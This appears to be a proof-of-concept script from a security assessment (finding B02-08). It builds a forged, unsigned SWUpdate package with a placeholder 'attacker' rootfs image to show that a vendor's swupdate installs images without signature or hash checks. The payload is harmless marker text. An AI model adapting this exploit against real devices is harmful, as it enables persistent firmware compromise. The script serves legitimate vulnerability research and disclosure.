#!/usr/bin/env python3
"""B02-08 Level-2 PoC: create the members of a forged, unsigned SWUpdate package.

usage: l2_make_swu.py <staging dir> <device string for the rootfs image>

The package has no sw-description.sig and the sw-description has no sha256 property --
exactly like the vendor image -- so the only integrity value is the check field of the
cpio container itself. The device string replaces the vendor's "/dev/mmcblk1p2": an
unprivileged qemu-user run cannot open a block device, and the value is attacker-chosen
anyway because sw-description is not authenticated.
"""
import gzip
import sys
from pathlib import Path

PAYLOAD = (b"ATTACKER-CONTROLLED ROOTFS IMAGE (B02-08 PoC, not a real ext4)\n"
           b"This stream was put into a hand-built, unsigned .swu and written by the vendor\n"
           b"/usr/bin/swupdate without any signature or hash check.\n"
           + bytes(range(256)) * 30 + b"\nEND OF ATTACKER IMAGE\n")


def main():
    staging, device = Path(sys.argv[1]), sys.argv[2]
    staging.mkdir(parents=True, exist_ok=True)
    gz = gzip.compress(PAYLOAD, compresslevel=9, mtime=0)
    desc = f'''software =
{{
\tvenus-version = "20991231235959 v9.99";

\tversion = "0.1.0";

\tstable: {{
\t\tcopy1: {{
\t\t\timages: (
\t\t\t\t{{
\t\t\t\t\tfilename = "attacker-rootfs.ext4.gz";
\t\t\t\t\tdevice = "{device}";
\t\t\t\t\tcompressed = true;
\t\t\t\t\tinstalled-directly = true;
\t\t\t\t}}
\t\t\t);
\t\t}};
\t}};
}}
'''.encode()
    for name, data in [("sw-description", desc), ("attacker-rootfs.ext4.gz", gz)]:
        (staging / name).write_bytes(data)
        (staging / name).chmod(0o644)
    (staging.parent / "attacker-rootfs.plain").write_bytes(PAYLOAD)   # reference copy, not packaged
    print(f'wrote sw-description ({len(desc)} B) and attacker-rootfs.ext4.gz ({len(gz)} B gzip, '
          f'{len(PAYLOAD)} B gunzipped) into {staging}/')


if __name__ == '__main__':
    main()
